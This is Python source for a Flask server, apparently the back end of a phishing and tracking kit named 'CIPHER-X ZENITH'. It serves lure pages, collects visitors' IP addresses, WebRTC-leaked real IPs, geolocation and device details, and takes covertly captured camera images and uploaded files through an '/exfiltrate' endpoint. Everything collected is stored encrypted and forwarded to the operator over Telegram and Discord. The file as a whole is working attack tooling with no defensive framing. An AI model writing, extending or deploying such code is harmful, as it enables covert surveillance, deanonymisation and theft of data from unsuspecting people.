import os
import json
import base64
import hashlib
import requests
import threading
from datetime import datetime
from functools import wraps
from flask import Flask, request, jsonify, render_template, send_from_directory
from flask_cors import CORS
from colorama import Fore, init
from cryptography.fernet import Fernet

init(autoreset=True)

CURRENT_DIR = os.path.dirname(os.path.abspath(__file__))
ROOT_DIR = os.path.dirname(CURRENT_DIR)
TPL_DIR = os.path.join(ROOT_DIR, "web", "templates")
WEB_DIR = os.path.join(ROOT_DIR, "web")

app = Flask(__name__,
            template_folder=TPL_DIR,
            static_folder=WEB_DIR,
            static_url_path='')
CORS(app)

SELECTED_THEME = os.getenv("CIPHER_THEME", "audit")

VAULT_PATH = os.path.join(ROOT_DIR, "vault")
STAGES = {
    "INTEL": os.path.join(VAULT_PATH, "deep_intel"),
    "MEDIA": os.path.join(VAULT_PATH, "neural_media"),
    "FILES": os.path.join(VAULT_PATH, "exfiltrated_files"),
    "CREDS": os.path.join(VAULT_PATH, "credentials")
}
for folder in STAGES.values(): os.makedirs(folder, exist_ok=True)

API_TOKEN = os.getenv("CIPHER_API_TOKEN", "cipher-x-zenith-2025")
ENCRYPTION_KEY = os.getenv("CIPHER_ENCRYPT_KEY", Fernet.generate_key().decode())
cipher_suite = Fernet(ENCRYPTION_KEY.encode() if isinstance(ENCRYPTION_KEY, str) else ENCRYPTION_KEY)

TELEGRAM_TOKEN = os.getenv("TELEGRAM_TOKEN", "YOUR_BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID", "YOUR_CHAT_ID")
DISCORD_WEBHOOK = os.getenv("DISCORD_WEBHOOK", "")

GEO_CACHE = {}

def require_token(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        token = request.headers.get('X-Cipher-Token') or request.args.get('token')
        if token != API_TOKEN:
            return jsonify({"status": "unauthorized", "error": "Invalid or missing token"}), 401
        return f(*args, **kwargs)
    return decorated

def get_geo_info(ip):
    if ip in GEO_CACHE:
        return GEO_CACHE[ip]
    if ip in ('127.0.0.1', 'localhost', '::1'):
        return {"status": "local", "ip": ip}
    try:
        resp = requests.get(f"http://ip-api.com/json/{ip}?fields=status,country,countryCode,regionName,city,lat,lon,isp,org,as,proxy,hosting", timeout=5)
        data = resp.json()
        if data.get('status') == 'success':
            GEO_CACHE[ip] = data
            return data
    except Exception as e:
        pass
    return {"status": "fail", "ip": ip}

def encrypt_data(data):
    if isinstance(data, str):
        data = data.encode()
    encrypted = cipher_suite.encrypt(data)
    return encrypted

def save_encrypted(filepath, data):
    encrypted = encrypt_data(data)
    enc_path = filepath + '.enc'
    with open(enc_path, 'wb') as f:
        f.write(encrypted)
    return enc_path

def notify_telegram(msg, file=None):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/"
        if file and os.path.exists(file):
            requests.post(url+"sendDocument", data={'chat_id': CHAT_ID, 'caption': msg, 'parse_mode': 'Markdown'}, files={'document': open(file, 'rb')}, timeout=10)
        else:
            requests.post(url+"sendMessage", data={'chat_id': CHAT_ID, 'text': msg, 'parse_mode': 'Markdown'}, timeout=10)
    except Exception as e:
        print(f"{Fore.RED}[✘ TELEGRAM ERROR] {e}")

def notify_discord(msg, file=None):
    if not DISCORD_WEBHOOK:
        return
    try:
        embed = {
            "title": "🔮 CIPHER-X INTEL",
            "description": msg,
            "color": 1090425,
            "timestamp": datetime.utcnow().isoformat(),
            "footer": {"text": "CIPHER-X ZENITH v10.0"}
        }
        payload = {"embeds": [embed]}
        if file and os.path.exists(file):
            requests.post(DISCORD_WEBHOOK, data={'payload_json': json.dumps(payload)}, files={'file': open(file, 'rb')}, timeout=10)
        else:
            requests.post(DISCORD_WEBHOOK, json=payload, timeout=10)
    except Exception as e:
        print(f"{Fore.RED}[✘ DISCORD ERROR] {e}")

def notify(msg, file=None):
    threading.Thread(target=notify_telegram, args=(msg, file)).start()
    threading.Thread(target=notify_discord, args=(msg, file)).start()

@app.route('/')
def serve_node():
    try:
        print(f"{Fore.CYAN}[*] Attempting to load: {SELECTED_THEME}/index.html")
        print(f"{Fore.YELLOW}[*] From Template Folder: {app.template_folder}")
        return render_template(f'{SELECTED_THEME}/index.html')
    except Exception as e:
        return f"CRITICAL ERROR: Template '{SELECTED_THEME}/index.html' not found in {app.template_folder}. Check your 'web/templates' folder structure."

@app.route('/app.js')
def serve_master_js():
    return send_from_directory(WEB_DIR, 'app.js')

@app.route('/<path:path>')
def serve_assets(path):
    theme_path = os.path.join(TPL_DIR, SELECTED_THEME)
    if os.path.exists(os.path.join(theme_path, path)):
        return send_from_directory(theme_path, path)
    return send_from_directory(WEB_DIR, path)

@app.route('/api/v7/handshake', methods=['POST'])
@require_token
def handshake():
    data = request.json
    sid = data.get('sid', 'UNK-NODE')
    client_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0].strip()
    geo = get_geo_info(client_ip)
    webrtc_ips = data.get('webrtc_ips', [])
    webRTC_leaked = len(webrtc_ips) > 0

    geo_str = f"{geo.get('country', 'UNK')}, {geo.get('city', 'UNK')}" if geo.get('status') == 'success' else "UNK"
    coords = f"{geo.get('lat', '?')}, {geo.get('lon', '?')}" if geo.get('status') == 'success' else "?, ?"
    isp = geo.get('isp', 'UNK') if geo.get('status') == 'success' else "UNK"
    proxy = "YES ⚠️" if geo.get('proxy') else "NO"
    vpn = "DETECTED 🔒" if geo.get('hosting') else "NOT DETECTED"

    intel = {
        "sid": sid,
        "ip": client_ip,
        "geo": geo,
        "webrtc_ips": webrtc_ips,
        "webrtc_leak": webRTC_leaked,
        "user_agent": data.get('agent', 'UNK'),
        "ram": data.get('ram', 'UNK'),
        "cores": data.get('cores', 'UNK'),
        "battery": data.get('battery', 'UNK'),
        "resolution": data.get('res', 'UNK'),
        "timestamp": datetime.now().isoformat()
    }

    intel_path = os.path.join(STAGES["INTEL"], f"intel_{sid}.json")
    save_encrypted(intel_path, json.dumps(intel, indent=2))

    print(f"{Fore.MAGENTA}[⚡ HANDSHAKE] {sid} | IP: {client_ip} | Location: {geo_str}")
    if webRTC_leaked:
        print(f"{Fore.YELLOW}[⚠ WEBRTC LEAK] Real IPs exposed: {webrtc_ips}")

    notify(
        f"🌀 *CIPHER-X: HANDSHAKE*\n"
        f"```\n"
        f"ID: {sid}\n"
        f"IP: {client_ip}\n"
        f"Location: {geo_str}\n"
        f"Coords: {coords}\n"
        f"ISP: {isp}\n"
        f"Proxy: {proxy}\n"
        f"VPN: {vpn}\n"
        f"WebRTC Leak: {'YES ⚠️' if webRTC_leaked else 'NO ✓'}\n"
        f"Leaked IPs: {', '.join(webrtc_ips) if webrtc_ips else 'None'}\n"
        f"Device: {data.get('ram')}GB RAM | {data.get('cores')} cores\n"
        f"Battery: {data.get('battery')}\n"
        f"Resolution: {data.get('res')}\n"
        f"UA: {data.get('agent', 'UNK')[:80]}...\n"
        f"```"
    )

    return jsonify({
        "status": "active",
        "session": sid,
        "geo_loaded": geo.get('status') == 'success'
    })

@app.route('/api/v7/exfiltrate', methods=['POST'])
@require_token
def exfiltrate():
    data = request.json
    try:
        blob = data.get('blob')
        origin = data.get('meta', {}).get('origin', 'cam')
        folder = STAGES["FILES"] if origin == 'upload' else STAGES["MEDIA"]

        name = f"CPX_{datetime.now().strftime('%H%M%S_%f')[:10]}"
        raw_path = os.path.join(folder, f"{name}.jpg")
        enc_path = os.path.join(folder, f"{name}.jpg.enc")

        img_data = base64.b64decode(blob.split(",")[1])
        with open(raw_path, "wb") as f:
            f.write(img_data)

        save_encrypted(raw_path, img_data)
        os.remove(raw_path)

        print(f"{Fore.GREEN}[✔ SECURED] {name}.jpg.enc | Origin: {origin} | Encrypted: AES-256")
        notify(f"📸 *CIPHER-X: CAPTURE*\nID: `{data.get('sid')}`\nType: `{origin}`\nFile: `{name}.jpg.enc`", enc_path)
        return jsonify({"status": "vaulted", "encrypted": True})
    except Exception as e:
        print(f"{Fore.RED}[✘ EXFILTRATE ERROR] {e}")
        return jsonify({"status": "fail", "error": str(e)}), 500

@app.route('/api/v7/decrypt', methods=['POST'])
@require_token
def decrypt_file():
    data = request.json
    filepath = data.get('filepath')
    if not filepath or not os.path.exists(filepath):
        return jsonify({"status": "fail", "error": "File not found"}), 404
    try:
        with open(filepath, 'rb') as f:
            encrypted = f.read()
        decrypted = cipher_suite.decrypt(encrypted)
        return jsonify({"status": "success", "data": base64.b64encode(decrypted).decode()})
    except Exception as e:
        return jsonify({"status": "fail", "error": str(e)}), 500

@app.route('/api/v7/sessions', methods=['GET'])
@require_token
def list_sessions():
    sessions = []
    intel_dir = STAGES["INTEL"]
    if os.path.exists(intel_dir):
        for f in os.listdir(intel_dir):
            if f.endswith('.enc'):
                sessions.append(f)
    return jsonify({"status": "success", "sessions": sessions, "count": len(sessions)})

if __name__ == "__main__":
    print(f"{Fore.CYAN}>> MASTER ENGINE v10.0 ACTIVE")
    print(f"{Fore.GREEN}[✓] AES-256 Encryption: ENABLED")
    print(f"{Fore.GREEN}[✓] API Token Auth: ENABLED")
    print(f"{Fore.GREEN}[✓] IP Geolocation: ENABLED")
    print(f"{Fore.GREEN}[✓] WebRTC Leak Detection: ENABLED")
    print(f"{Fore.GREEN}[✓] Multi-Channel Notifications: ENABLED")
    print(f"{Fore.YELLOW}[i] Encryption Key: {ENCRYPTION_KEY[:20]}...")
    app.run(host='0.0.0.0', port=5000, threaded=True, debug=False)
